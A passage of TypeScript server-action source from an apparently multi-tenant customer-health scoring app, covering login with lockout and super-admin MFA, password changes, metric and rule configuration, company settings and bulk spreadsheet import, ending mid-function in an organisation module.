export async function loginAction(_: LoginResult, fd: FormData): Promise<LoginResult> {
  const email = String(fd.get("email") || "").trim().toLowerCase().slice(0, 254);
  const password = String(fd.get("password") || "").slice(0, 200);
  if (!email || !password) return { error: INVALID_LOGIN };
  const info = await clientInfo();
  // locked e-mail or IP: refuse before looking at the password, the same way for real and unknown e-mails
  const wait = lockedMinutes(email, info.ip);
  if (wait) {
    auditLogin("auth.login.locked", info, email, lookupUser(email), "attempt while locked");
    return { error: lockMessage(wait) };
  }
  const user = lookupUser(email);
  // unknown e-mail: still run one bcrypt comparison so the response time does not reveal who has an account
  const ok = user ? verifyPassword(user, password) : (verifyPassword({ password_hash: DUMMY_HASH } as User, password), false);
  if (!user || !ok) {
    const nowLocked = recordFailure(email, info.ip);
    auditLogin("auth.login.failure", info, email, user, user ? "wrong password" : "unknown e-mail");
    if (nowLocked) {
      auditLogin("auth.login.locked", info, email, user, `locked for ${LOGIN_LIMITS.lockMinutes} minutes`);
      return { error: lockMessage(LOGIN_LIMITS.lockMinutes) };
    }
    return { error: INVALID_LOGIN };
  }
  if (user.status !== "active") {
    auditLogin("auth.login.failure", info, email, user, "user disabled");
    return { error: "This user is disabled. Contact your company admin." };
  }
  if (user.tenant_id) {
    const t = db().prepare("SELECT status FROM tenants WHERE id = ?").get(user.tenant_id) as Pick<Tenant, "status"> | undefined;
    if (!t || t.status !== "active") {
      auditLogin("auth.login.failure", info, email, user, "company suspended");
      return { error: "Your company workspace is suspended. Contact the platform owner." };
    }
  }
  recordSuccess(email);
  auditLogin("auth.login.success", info, email, user);
  if (user.must_change_password) {
    // new account, admin reset or a published password: nothing else works until they pick their own
    await createSession(user.id, "password");
    return { redirectTo: STAGE_PATH.password };
  }
  if (user.is_super_admin) {
    // the Super Admin always needs a code from their authenticator app as well
    await createSession(user.id, "mfa");
    return { redirectTo: STAGE_PATH.mfa };
  }
  await createSession(user.id);
  return { redirectTo: homeFor(user) };
}

const homeFor = (user: User) => (user.is_super_admin ? "/platform" : "/w");

/**
 * First sign-in (or after an admin reset): the user replaces the password they were given with
 * their own. Their other sessions are closed, and the published demo passwords are never accepted.
 */
export type StepResult = { ok?: string; error?: string; redirectTo?: string } | null;

export async function setNewPasswordAction(_: StepResult, fd: FormData): Promise<StepResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const pending = await getPendingSession("password");
  if (!pending) return { error: "Your sign-in has expired. Please sign in again.", redirectTo: "/login" };
  const next = String(fd.get("next") || "");
  const confirm = String(fd.get("confirm") || "");
  if (next !== confirm) return { error: "The two passwords do not match." };
  const policy = passwordPolicyError(next);
  if (policy) return { error: policy };
  if (isPublishedPassword(next)) return { error: "That password is published in the product documentation. Choose a different one." };
  if (verifyPassword(pending.user, next)) return { error: "Choose a password different from the one you were given." };
  db().prepare("UPDATE users SET password_hash = ?, must_change_password = 0 WHERE id = ?").run(hashPassword(next), pending.user.id);
  db().prepare("DELETE FROM sessions WHERE user_id = ? AND token != ?").run(pending.user.id, pending.token);
  const u = pending.user;
  setSessionStage(pending.token, u.is_super_admin ? "mfa" : null);
  db().prepare(
    `INSERT INTO audit_log (scope, tenant_id, actor_id, actor_email, action, details) VALUES (?, ?, ?, ?, 'user.password.set_first', 'Chose own password at sign-in')`
  ).run(u.is_super_admin ? "platform" : "company", u.tenant_id, u.id, u.email);
  return { ok: "Password set.", redirectTo: u.is_super_admin ? STAGE_PATH.mfa : homeFor(u) };
}

/**
 * Super Admin second step: a 6-digit code from an authenticator app. The first time, the code
 * confirms the app was set up with the secret shown on /mfa. Wrong codes count towards the same
 * lockout as wrong passwords, and a code cannot be used twice.
 */
export async function verifyMfaAction(_: StepResult, fd: FormData): Promise<StepResult> {
  const pending = await getPendingSession("mfa");
  if (!pending) return { error: "Your sign-in has expired. Please sign in again.", redirectTo: "/login" };
  const info = await clientInfo();
  const u = db().prepare("SELECT * FROM users WHERE id = ?").get(pending.user.id) as User;
  const email = u.email.toLowerCase();
  const wait = lockedMinutes(email, info.ip);
  if (wait) return { error: lockMessage(wait) };
  if (!u.mfa_secret) return { error: "Open the setup page again to get your key.", redirectTo: STAGE_PATH.mfa };
  const step = verifyTotp(u.mfa_secret, String(fd.get("code") || ""), u.mfa_last_step ?? null);
  if (step == null) {
    const nowLocked = recordFailure(email, info.ip);
    auditLogin("auth.mfa.failure", info, email, u, "wrong or reused code");
    if (nowLocked) {
      invalidateSessionToken(pending.token);
      auditLogin("auth.login.locked", info, email, u, `locked for ${LOGIN_LIMITS.lockMinutes} minutes after wrong codes`);
      return { error: lockMessage(LOGIN_LIMITS.lockMinutes), redirectTo: "/login" };
    }
    return { error: "That code is not valid. Enter the current 6-digit code from your authenticator app." };
  }
  const enrolling = !u.mfa_enabled;
  db().prepare("UPDATE users SET mfa_enabled = 1, mfa_last_step = ? WHERE id = ?").run(step, u.id);
  recordSuccess(email);
  setSessionStage(pending.token, null);
  if (enrolling) auditLogin("auth.mfa.enrolled", info, email, u);
  auditLogin("auth.mfa.success", info, email, u);
  return { ok: "Verified.", redirectTo: homeFor(u) };
}

export async function logoutAction() {
  await destroySession();
  redirect("/login");
}

export async function exitImpersonationAction() {
  const ctx = await getCtx();
  if (ctx?.isSuper && ctx.impersonating) {
    audit(ctx, "platform", "tenant.inspect.exit", `Exited workspace of ${ctx.tenant!.name}`, { tenantId: ctx.tenant!.id });
    setImpersonation(ctx.token, null);
  }
  redirect("/platform");
}

export async function changeOwnPasswordAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireCtx();
  const current = String(fd.get("current") || "");
  const next = String(fd.get("next") || "");
  if (!verifyPassword(ctx.user, current)) return { error: "Current password is incorrect." };
  const policy = passwordPolicyError(next);
  if (policy) return { error: policy };
  if (isPublishedPassword(next)) return { error: "That password is published in the product documentation. Choose a different one." };
  db().prepare("UPDATE users SET password_hash = ? WHERE id = ?").run(hashPassword(next), ctx.user.id);
  audit(ctx, ctx.isSuper ? "platform" : "company", "user.password.change", "Changed own password", ctx.isSuper ? { tenantId: null } : {});
  return { ok: "Password updated." };
}
```

### app/actions/config.ts

218 lines

```ts
"use server";
import { revalidatePath } from "next/cache";
import { db } from "@/lib/db";
import { requireTenantAdmin } from "@/lib/auth";
import { fieldLengthError, formulaError, lengthError, TEXT_LIMITS } from "@/lib/text-input";
import { audit } from "@/lib/audit";
import { rescoreMessage, rescoreTenant } from "@/lib/scoring";
import { comparatorsFor, isNumericFormat, metricOptions, nodeMetricIds } from "@/lib/metric-utils";
import { isMetricCategory } from "@/lib/categories";
import type { ActionResult, ConditionNode, Metric, MetricFormat, Rule } from "@/lib/types";

const str = (fd: FormData, k: string) => String(fd.get(k) ?? "").trim();
const FORMATS: MetricFormat[] = ["percent", "number", "currency", "picklist", "boolean"];

function readMetricForm(fd: FormData) {
  const name = str(fd, "name");
  const format = str(fd, "format") as MetricFormat;
  if (!name) throw new Error("Metric name is required.");
  if (!FORMATS.includes(format)) throw new Error("Choose a format.");
  const kind = str(fd, "kind") === "qualitative" ? "qualitative" : "quantitative";
  const direction = str(fd, "direction") === "lower" ? "lower" : "higher";
  const editable_by = str(fd, "editable_by") === "csm" ? "csm" : "admin";
  const options = format === "picklist" ? str(fd, "options").split(/[\n,]/).map((s) => s.trim()).filter(Boolean) : [];
  if (format === "picklist" && options.length < 2) throw new Error("A picklist needs at least two options (comma or newline separated).");
  const category = str(fd, "category") || "other";
  if (!isMetricCategory(category)) throw new Error("Choose a category.");
  return { name, format, kind, direction, editable_by, options, description: str(fd, "description"), category };
}

export async function createMetricAction(_: ActionResult, fd: FormData): Promise<ActionResult & { metric?: Metric }> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  try {
    const m = readMetricForm(fd);
    if (db().prepare("SELECT 1 FROM metrics WHERE tenant_id = ? AND name = ?").get(ctx.tenant.id, m.name)) return { error: `Metric "${m.name}" already exists.` };
    const order = (db().prepare("SELECT COALESCE(MAX(sort_order), -1) + 1 n FROM metrics WHERE tenant_id = ?").get(ctx.tenant.id) as { n: number }).n;
    const r = db().prepare("INSERT INTO metrics (tenant_id, name, kind, format, options_json, direction, editable_by, description, sort_order, category) VALUES (?,?,?,?,?,?,?,?,?,?)")
      .run(ctx.tenant.id, m.name, m.kind, m.format, JSON.stringify(m.options), m.direction, m.editable_by, m.description, order, m.category);
    audit(ctx, "company", "metric.create", { ...m, options: m.options.join(", ") });
    revalidatePath("/w", "layout");
    const metric = db().prepare("SELECT * FROM metrics WHERE id = ?").get(r.lastInsertRowid) as Metric;
    return { ok: `Metric "${m.name}" created.`, metric };
  } catch (e) {
    return { error: (e as Error).message };
  }
}

export async function updateMetricAction(metricId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const old = db().prepare("SELECT * FROM metrics WHERE id = ? AND tenant_id = ?").get(metricId, ctx.tenant.id) as Metric | undefined;
  if (!old) return { error: "Metric not found." };
  try {
    const m = readMetricForm(fd);
    if (db().prepare("SELECT 1 FROM metrics WHERE tenant_id = ? AND name = ? AND id != ?").get(ctx.tenant.id, m.name, metricId)) return { error: "Name already used." };
    const formatChanged = old.format !== m.format && !(isNumericFormat(old.format) && isNumericFormat(m.format));
    db().prepare("UPDATE metrics SET name=?, kind=?, format=?, options_json=?, direction=?, editable_by=?, description=?, category=? WHERE id = ? AND tenant_id = ?")
      .run(m.name, m.kind, m.format, JSON.stringify(m.options), m.direction, m.editable_by, m.description, m.category, metricId, ctx.tenant.id);
    let cleared = 0;
    if (formatChanged) cleared = db().prepare("DELETE FROM metric_values WHERE metric_id = ?").run(metricId).changes;
    else if (m.format === "picklist") {
      // drop stored values no longer in the option list
      const opts = m.options;
      const rows = db().prepare("SELECT account_id, value_text FROM metric_values WHERE metric_id = ?").all(metricId) as { account_id: number; value_text: string }[];
      for (const r of rows) if (!opts.includes(r.value_text)) cleared += db().prepare("DELETE FROM metric_values WHERE metric_id = ? AND account_id = ?").run(metricId, r.account_id).changes;
    }
    audit(ctx, "company", "metric.update", { metric: old.name, ...m, options: m.options.join(", "), values_cleared: cleared });
    const rs = await rescoreTenant(ctx.tenant.id);
    revalidatePath("/w", "layout");
    return { ok: `Saved.${cleared ? ` ${cleared} incompatible stored value(s) were cleared.` : ""} ${rescoreMessage(rs)}` };
  } catch (e) {
    return { error: (e as Error).message };
  }
}

function rulesUsingMetric(tenantId: number, metricId: number): string[] {
  const rules = db().prepare("SELECT * FROM rules WHERE tenant_id = ?").all(tenantId) as Rule[];
  return rules.filter((r) => { try { return nodeMetricIds(JSON.parse(r.condition_json)).has(metricId); } catch { return false; } }).map((r) => r.name);
}

export async function deleteMetricAction(metricId: number, _: ActionResult): Promise<ActionResult> {
  const ctx = await requireTenantAdmin();
  const m = db().prepare("SELECT * FROM metrics WHERE id = ? AND tenant_id = ?").get(metricId, ctx.tenant.id) as Metric | undefined;
  if (!m) return { error: "Not found." };
  const used = rulesUsingMetric(ctx.tenant.id, metricId);
  if (used.length) return { error: `Used by rule(s): ${used.join("; ")}. Edit or delete those rules first.` };
  db().prepare("DELETE FROM metrics WHERE id = ? AND tenant_id = ?").run(metricId, ctx.tenant.id);
  audit(ctx, "company", "metric.delete", { name: m.name });
  revalidatePath("/w", "layout");
  return { ok: "Deleted." };
}

export async function moveMetricAction(metricId: number, dir: -1 | 1) {
  const ctx = await requireTenantAdmin();
  const list = db().prepare("SELECT id FROM metrics WHERE tenant_id = ? ORDER BY sort_order, id").all(ctx.tenant.id) as { id: number }[];
  const i = list.findIndex((x) => x.id === metricId);
  const j = i + dir;
  if (i < 0 || j < 0 || j >= list.length) return;
  [list[i], list[j]] = [list[j], list[i]];
  const up = db().prepare("UPDATE metrics SET sort_order = ? WHERE id = ?");
  db().transaction(() => list.forEach((x, k) => up.run(k, x.id)))();
  revalidatePath("/w", "layout");
}

// ---------- Rules ----------
function validateNode(node: ConditionNode, metrics: Map<number, Metric>, depth = 0): void {
  if (depth > 8) throw new Error("Rule nesting is too deep.");
  if (node.type === "group") {
    if (node.op !== "AND" && node.op !== "OR") throw new Error("Invalid group operator.");
    if (!node.children.length) throw new Error("Every group needs at least one condition.");
    node.children.forEach((c) => validateNode(c, metrics, depth + 1));
    return;
  }
  const m = metrics.get(node.metricId);
  if (!m) throw new Error("A condition references a metric that no longer exists.");
  if (!comparatorsFor(m.format).includes(node.cmp)) throw new Error(`Operator ${node.cmp} is not valid for ${m.name}.`);
  if (isNumericFormat(m.format)) {
    if (node.value === "" || !Number.isFinite(Number(node.value))) throw new Error(`Enter a number for ${m.name}.`);
    if (node.cmp === "between" && (node.value2 == null || node.value2 === "" || !Number.isFinite(Number(node.value2)))) throw new Error(`Enter both bounds for ${m.name}.`);
  } else if (m.format === "picklist") {
    if (!metricOptions(m).includes(node.value)) throw new Error(`Choose an option for ${m.name}.`);
  } else if (!["Yes", "No"].includes(node.value)) throw new Error(`Choose Yes or No for ${m.name}.`);
}

export async function saveRuleAction(ruleId: number | null, payload: { name: string; points: number; flag: string; active: boolean; condition: ConditionNode; recommendation?: string; raise_alert?: boolean;
  /** "score_drop": alert when health falls by drop_points (1-100) within lookback_days (1-365); no points, no condition */
  kind?: "metric" | "score_drop"; drop_points?: number; lookback_days?: number;
}): Promise<ActionResult> {
  const ctx = await requireTenantAdmin();
  const t = ctx.tenant.id;
  const metrics = new Map((db().prepare("SELECT * FROM metrics WHERE tenant_id = ?").all(t) as Metric[]).map((m) => [m.id, m]));
  const drop = payload.kind === "score_drop";
  if (payload.kind != null && payload.kind !== "metric" && !drop) return { error: "Invalid rule type." };
  try {
    if (!payload.name?.trim()) throw new Error("Rule name is required.");
    { const e = lengthError("Rule name", payload.name.trim()); if (e) throw new Error(e + "."); }
    if (!["none", "yellow", "red"].includes(payload.flag)) throw new Error("Invalid flag.");
    if (drop) {
      const x = Number(payload.drop_points), n = Number(payload.lookback_days);
      if (!Number.isInteger(x) || x < 1 || x > 100) throw new Error("The drop must be a whole number of points from 1 to 100.");
      if (!Number.isInteger(n) || n < 1 || n > 365) throw new Error("The period must be a whole number of days from 1 to 365.");
    } else {
      if (JSON.stringify(payload.condition ?? null).length > 20000) throw new Error("This rule has too many conditions.");
      if (!Number.isFinite(payload.points) || Math.abs(payload.points) > 1000) throw new Error("Points must be a number.");
      validateNode(payload.condition, metrics);
    }
  } catch (e) {
    return { error: (e as Error).message };
  }
  const recommendation = String(payload.recommendation ?? "").trim();
  { const e = lengthError("Recommended action", recommendation, TEXT_LIMITS.recommendation) ?? formulaError("Recommended action", recommendation); if (e) return { error: e.replace(/\.?$/, ".") }; }
  // a score-drop rule has no condition and gives no points; it always raises an alert
  const json = drop ? JSON.stringify({ type: "group", op: "AND", children: [] }) : JSON.stringify(payload.condition);
  const points = drop ? 0 : Math.round(payload.points);
  const kind = drop ? "score_drop" : "metric";
  const dropPoints = drop ? Number(payload.drop_points) : null, lookback = drop ? Number(payload.lookback_days) : null;
  // not given (older callers): rules that flag Amber/Red raise alerts
  const raise = drop || (payload.raise_alert ?? payload.flag !== "none") ? 1 : 0;
  if (ruleId) {
    const r = db().prepare("UPDATE rules SET name=?, condition_json=?, points=?, flag=?, active=?, recommendation=?, raise_alert=?, kind=?, drop_points=?, lookback_days=? WHERE id = ? AND tenant_id = ?")
      .run(payload.name.trim(), json, points, payload.flag, payload.active ? 1 : 0, recommendation, raise, kind, dropPoints, lookback, ruleId, t);
    if (!r.changes) return { error: "Rule not found." };
  } else {
    const order = (db().prepare("SELECT COALESCE(MAX(sort_order), -1) + 1 n FROM rules WHERE tenant_id = ?").get(t) as { n: number }).n;
    ruleId = Number(db().prepare("INSERT INTO rules (tenant_id, name, condition_json, points, flag, active, sort_order, recommendation, raise_alert, kind, drop_points, lookback_days) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)")
      .run(t, payload.name.trim(), json, points, payload.flag, payload.active ? 1 : 0, order, recommendation, raise, kind, dropPoints, lookback).lastInsertRowid);
  }
  audit(ctx, "company", "rule.save", { rule: payload.name, kind, ...(drop ? { drop_points: dropPoints, lookback_days: lookback } : { points }), flag: payload.flag, active: payload.active, recommendation, raise_alert: !!raise });
  const rs = await rescoreTenant(t);
  revalidatePath("/w", "layout");
  return { ok: rs.background ? `Rule saved. ${rescoreMessage(rs)}` : `Rule saved. ${rs.count} account score(s) recalculated.` };
}

export async function deleteRuleAction(ruleId: number) {
  const ctx = await requireTenantAdmin();
  const r = db().prepare("SELECT name FROM rules WHERE id = ? AND tenant_id = ?").get(ruleId, ctx.tenant.id) as { name: string } | undefined;
  if (!r) return;
  db().prepare("DELETE FROM rules WHERE id = ? AND tenant_id = ?").run(ruleId, ctx.tenant.id);
  audit(ctx, "company", "rule.delete", { rule: r.name });
  await rescoreTenant(ctx.tenant.id);
  revalidatePath("/w", "layout");
}

export async function toggleRuleAction(ruleId: number) {
  const ctx = await requireTenantAdmin();
  const r = db().prepare("SELECT name, active FROM rules WHERE id = ? AND tenant_id = ?").get(ruleId, ctx.tenant.id) as { name: string; active: number } | undefined;
  if (!r) return;
  db().prepare("UPDATE rules SET active = ? WHERE id = ?").run(r.active ? 0 : 1, ruleId);
  audit(ctx, "company", r.active ? "rule.deactivate" : "rule.activate", { rule: r.name });
  await rescoreTenant(ctx.tenant.id);
  revalidatePath("/w", "layout");
}

// ---------- Company settings ----------
export async function updateCompanySettingsAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireTenantAdmin();
  const sched = str(fd, "report_schedule");
  if (!["daily", "weekly", "monthly"].includes(sched)) return { error: "Invalid schedule." };
  const n = (k: string, lo: number, hi: number) => {
    const v = Number(str(fd, k));
    if (!Number.isFinite(v) || v < lo || v > hi) throw new Error(`${k.replace(/_/g, " ")} must be between ${lo} and ${hi}.`);
    return Math.round(v);
  };
  try {
    const base = n("base_score", 0, 1000), green = n("green_min", 0, 1000), yellow = n("yellow_min", 0, 1000);
    if (yellow > green) return { error: "Amber threshold must be at or below the Green threshold." };
    const rw = n("renewal_window_days", 1, 730), stale = n("stale_days", 1, 365);
    db().prepare("UPDATE tenants SET report_schedule=?, base_score=?, green_min=?, yellow_min=?, renewal_window_days=?, stale_days=? WHERE id = ?")
      .run(sched, base, green, yellow, rw, stale, ctx.tenant.id);
    audit(ctx, "company", "settings.update", { report_schedule: sched, base_score: base, green_min: green, yellow_min: yellow, renewal_window_days: rw, stale_days: stale });
  } catch (e) {
    return { error: (e as Error).message };
  }
  const rs = await rescoreTenant(ctx.tenant.id);
  revalidatePath("/w", "layout");
  return { ok: `Settings saved. ${rescoreMessage(rs)}` };
}
```

### app/actions/import.ts

184 lines

```ts
"use server";
import { revalidatePath } from "next/cache";
import { db, tx } from "@/lib/db";
import { requireTenantAdmin } from "@/lib/auth";
import { audit } from "@/lib/audit";
import { tenantMetrics, writeMetricValue } from "@/lib/accounts";
import { inSlices, recalcAccountsAsync } from "@/lib/scoring";
import { parseMetricInput } from "@/lib/metric-utils";
import { renewalDrivenDate, syncRenewalCountdown } from "@/lib/renewal-sync";
import { assertValidParent } from "@/lib/hierarchy";
import { cleanLabel } from "@/lib/hierarchy-shared";
import { dupKey, formulaError, lengthError, TEXT_LIMITS } from "@/lib/text-input";
import { parseCalendarDate, type DateOrder } from "@/lib/dates";

export interface ImportRow {
  name: string;
  /** row number in the spreadsheet (header = 1); defaults to the position in the list + 2 */
  line?: number;
  ownerId?: number | null; // undefined = not mapped (leave as is)
  buId?: number | null;
  renewal?: string | null;
  /** customer hierarchy: name of the Parent account (matched case-insensitively in this company); undefined = not mapped */
  parentName?: string | null;
  childSegment?: string | null;
  metrics: Record<string, { v: unknown; w?: string }>;
}
export interface ImportResult { error?: string; created?: number; updated?: number; unchanged?: number; errors?: string[]; fileName?: string }

/** companies with an import in progress (this server process) */
const importing = new Set<number>();

/** Renewal dates are calendar dates: read as written, never through the server's local time (H5). */
function toDate(s: string, order?: DateOrder): string {
  const r = parseCalendarDate(s, order);
  if ("error" in r) throw new Error(`renewal date ${r.error}`);
  return r.date;
}

export async function importAccountsAction(payload: { fileName: string; rows: ImportRow[]; blankClears: boolean; dateOrder?: DateOrder }): Promise<ImportResult> {
  const ctx = await requireTenantAdmin();
  const t = ctx.tenant.id;
  if (!Array.isArray(payload.rows) || payload.rows.length === 0) return { error: "No rows to import." };
  if (payload.rows.length > 50000) return { error: "Too many rows (max 50,000 per file)." };
  payload.fileName = String(payload.fileName ?? "").slice(0, TEXT_LIMITS.name);
  const validUsers = new Set((db().prepare("SELECT id FROM users WHERE tenant_id = ?").all(t) as { id: number }[]).map((r) => r.id));
  const validBus = new Set((db().prepare("SELECT id FROM business_units WHERE tenant_id = ?").all(t) as { id: number }[]).map((r) => r.id));
  const metrics = new Map(tenantMetrics(t).map((m) => [String(m.id), m]));
  let created = 0, updated = 0, unchanged = 0;
  const errors: string[] = [];
  const touched: number[] = [];
  const findAcc = db().prepare("SELECT * FROM accounts WHERE tenant_id = ? AND name = ? COLLATE NOCASE");
  // per row: account id, whether it was created now, and the change log (written after both passes)
  const done: { line: number; name: string; id: number; isNew: boolean; changes: string[] }[] = [];
  const lineOf = (r: ImportRow, i: number) => (Number.isInteger(r.line) && r.line! > 1 ? r.line! : i + 2);
  // the same account twice in one file is never merged silently: the preview asks which row to keep,
  // and any duplicates that still arrive here are all skipped with a message
  const byName = new Map<string, number[]>();
  payload.rows.forEach((r, i) => { const k = dupKey(r.name); if (k) byName.set(k, [...(byName.get(k) ?? []), lineOf(r, i)]); });

  // H2: the work runs in ~12 ms slices (one transaction each) so other companies are served in between;
  // only one import per company at a time
  if (importing.has(t)) return { error: "An import is already running for this company. Try again when it has finished." };
  importing.add(t);
  try {
    // pass 1: create / update every account and its metrics
    await inSlices(payload.rows, (r, i) => {
      const line = lineOf(r, i); // header is row 1
      const name = String(r.name ?? "").trim();
      if (!name) { errors.push(`Row ${line}: missing Account Name — skipped`); return; }
      const shown = name.length > 60 ? name.slice(0, 57) + "…" : name; // keep messages readable
      const twins = byName.get(dupKey(name))!;
      if (twins.length > 1) {
        errors.push(`Row ${line} (${shown}): duplicate Account Name, also on row ${twins.filter((x) => x !== line).join(", ")}; choose which row to keep in the import preview — skipped`);
        return;
      }
      try {
        // H4: over-long text is refused, not cut short silently
        for (const e of [lengthError("Account Name", name), lengthError("Parent Account Name", r.parentName), lengthError("Child segment", r.childSegment, TEXT_LIMITS.segment)])
          if (e) throw new Error(e);
        for (const [mid, cell] of Object.entries(r.metrics ?? {})) { const e = lengthError(`Value for ${metrics.get(mid)?.name ?? "a metric"}`, cell?.v, TEXT_LIMITS.name); if (e) throw new Error(e); }
        // H3: a name that starts like a formula would run in Excel when someone opens an export
        if (!findAcc.get(t, name)) { const fe = formulaError("Account Name", name); if (fe) throw new Error(fe); }
        if (r.childSegment) { const fe = formulaError("Child segment", String(r.childSegment).trim()); if (fe) throw new Error(fe); }
        if (r.ownerId != null && !validUsers.has(r.ownerId)) throw new Error("unknown owner");
        if (r.buId != null && !validBus.has(r.buId)) throw new Error("unknown internal business unit");
        const renewal = r.renewal === undefined ? undefined : r.renewal ? toDate(String(r.renewal), payload.dateOrder === "dmy" || payload.dateOrder === "mdy" ? payload.dateOrder : undefined) : null;
        // every value is checked before anything is written: a row with one bad value is skipped as a whole
        for (const [mid, cell] of Object.entries(r.metrics ?? {})) {
          const m = metrics.get(mid);
          if (!m || cell.v === null || cell.v === undefined || String(cell.v).trim() === "") continue;
          parseMetricInput(m, cell.v, cell.w);
        }
        const changes: string[] = [];
        let acc = findAcc.get(t, name) as { id: number; owner_id: number | null; bu_id: number | null; renewal_date: string | null } | undefined;
        const isNew = !acc;
        if (!acc) {
          const id = Number(db().prepare("INSERT INTO accounts (tenant_id, name, owner_id, bu_id, renewal_date) VALUES (?,?,?,?,?)")
            .run(t, name, r.ownerId ?? null, r.buId ?? null, renewal ?? null).lastInsertRowid);
          acc = { id, owner_id: r.ownerId ?? null, bu_id: r.buId ?? null, renewal_date: renewal ?? null };
          changes.push("Created via import");
        } else {
          const sets: string[] = [], vals: unknown[] = [];
          if (r.ownerId !== undefined && (r.ownerId !== null || payload.blankClears) && r.ownerId !== acc.owner_id) { sets.push("owner_id = ?"); vals.push(r.ownerId); changes.push("Owner changed"); }
          if (r.buId !== undefined && (r.buId !== null || payload.blankClears) && r.buId !== acc.bu_id) { sets.push("bu_id = ?"); vals.push(r.buId); changes.push("Internal Business Unit changed"); }
          if (renewal !== undefined && (renewal !== null || payload.blankClears) && renewal !== acc.renewal_date) { sets.push("renewal_date = ?"); vals.push(renewal); changes.push(`Renewal date: ${acc.renewal_date ?? "—"} → ${renewal ?? "—"}`); }
          if (sets.length) db().prepare(`UPDATE accounts SET ${sets.join(", ")}, updated_at = datetime('now') WHERE id = ?`).run(...vals, acc.id);
        }
        for (const [mid, cell] of Object.entries(r.metrics ?? {})) {
          const m = metrics.get(mid);
          if (!m) continue;
          const blank = cell.v === null || cell.v === undefined || String(cell.v).trim() === "";
          if (blank && !payload.blankClears) continue;
          if (renewalDrivenDate(t, acc.id, m.id)) continue; // the Renewal Date wins: counted down after the import
          try {
            const c = writeMetricValue(t, acc.id, m, cell.v, ctx.user.id, "import", cell.w);
            if (c) changes.push(c);
          } catch (e) {
            errors.push(`Row ${line} (${shown}): ${(e as Error).message}`);
          }
        }
        done.push({ line, name, id: acc.id, isNew, changes });
      } catch (e) {
        errors.push(`Row ${line} (${shown}): ${(e as Error).message} — skipped`);
      }
    });

    const byLine = new Map(done.map((x) => [x.line, x]));
    // pass 2: link Child accounts to Parents (a parent may appear anywhere in the file, or already exist)
    await inSlices(payload.rows, (r, i) => {
      if (r.parentName === undefined && r.childSegment === undefined) return;
      const d = byLine.get(lineOf(r, i));
      if (!d) return;
      try {
        const cur = db().prepare("SELECT parent_account_id, child_segment_label, owner_id FROM accounts WHERE id = ? AND tenant_id = ?")
          .get(d.id, t) as { parent_account_id: number | null; child_segment_label: string | null; owner_id: number | null };
        let parentId = cur.parent_account_id;
        const pn = cleanLabel(r.parentName, 200);
        if (r.parentName !== undefined) {
          if (pn) {
            const p = findAcc.get(t, pn) as { id: number } | undefined;
            if (!p) throw new Error(`parent account "${pn}" not found (add it as its own row or create it first)`);
            parentId = p.id;
          } else if (payload.blankClears) parentId = null;
        }
        const parent = assertValidParent(t, d.id, parentId);
        let segment = cur.child_segment_label;
        const seg = cleanLabel(r.childSegment);
        if (r.childSegment !== undefined && (seg || payload.blankClears)) segment = seg;
        if (parentId == null) segment = null;
        let owner = cur.owner_id;
        // CSM inheritance: a new Child without an owner in the file takes its Parent's CSM
        if (parent && d.isNew && r.ownerId == null && owner == null && parent.owner_id != null) owner = parent.owner_id;
        if (parentId !== cur.parent_account_id || segment !== cur.child_segment_label || owner !== cur.owner_id) {
          db().prepare("UPDATE accounts SET parent_account_id = ?, child_segment_label = ?, owner_id = ?, child_dimension_type = CASE WHEN ? IS NULL THEN child_dimension_type ELSE NULL END, updated_at = datetime('now') WHERE id = ? AND tenant_id = ?")
            .run(parentId, segment, owner, parentId, d.id, t);
          if (parentId !== cur.parent_account_id) d.changes.push(parent ? `Linked as Child of ${parent.name}` : "Unlinked from Parent account");
          if (segment !== cur.child_segment_label) d.changes.push(`Child segment: ${cur.child_segment_label ?? "—"} → ${segment ?? "—"}`);
          if (owner !== cur.owner_id) d.changes.push("CSM inherited from Parent account");
        }
      } catch (e) {
        errors.push(`Row ${d.line} (${d.name}): hierarchy not applied — ${(e as Error).message}`);
      }
    });

    await inSlices(done, (d) => {
      if (d.isNew) created++;
      else if (d.changes.length) updated++;
      else unchanged++;
      if (d.changes.length) {
        touched.push(d.id);
        audit(ctx, "company", "account.import", `${payload.fileName}: ${d.changes.join("; ")}`, { accountId: d.id });
      }
    });
    if (touched.length) {
      syncRenewalCountdown(t, touched); // Days to Renewal follows the renewal date
      await recalcAccountsAsync(t, touched);
    }
  } finally {
    importing.delete(t);
  }
  audit(ctx, "company", "import.complete", { file: payload.fileName, rows: payload.rows.length, created, updated, unchanged, errors: errors.length });
  revalidatePath("/w", "layout");
  return { created, updated, unchanged, errors: errors.slice(0, 200), fileName: payload.fileName };
}
```

### app/actions/org.ts

362 lines

```ts
"use server";
import { revalidatePath } from "next/cache";
import { db, tx } from "@/lib/db";
import { hashPassword, requireTenantAdmin, tempPassword, type TenantCtx } from "@/lib/auth";
import { fieldLengthError, TEXT_LIMITS } from "@/lib/text-input";
import { PASSWORD_POLICY_MESSAGE, passwordPolicyError } from "@/lib/password-policy";
import { audit } from "@/lib/audit";
import { subtreeUserIds } from "@/lib/scope";
import { buWouldCycle } from "@/lib/bu";
import { normalizeCountry } from "@/lib/countries";
import type { ActionResult, Tenant, User } from "@/lib/types";
import { USER_DELETE_REASONS } from "@/lib/constants";
import { backupBeforeDeletion, removeUserUploads } from "@/lib/retention";
import { redirect } from "next/navigation";
import { clearSignInLock } from "@/lib/login-guard";

const str = (fd: FormData, k: string) => String(fd.get(k) ?? "").trim();
const optId = (fd: FormData, k: string) => { const v = str(fd, k); return v ? Number(v) : null; };
const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

function refresh() { revalidatePath("/w", "layout"); }

function seatCheck(t: Tenant): string | null {
  const used = (db().prepare("SELECT COUNT(*) c FROM users WHERE tenant_id = ? AND status = 'active'").get(t.id) as { c: number }).c;
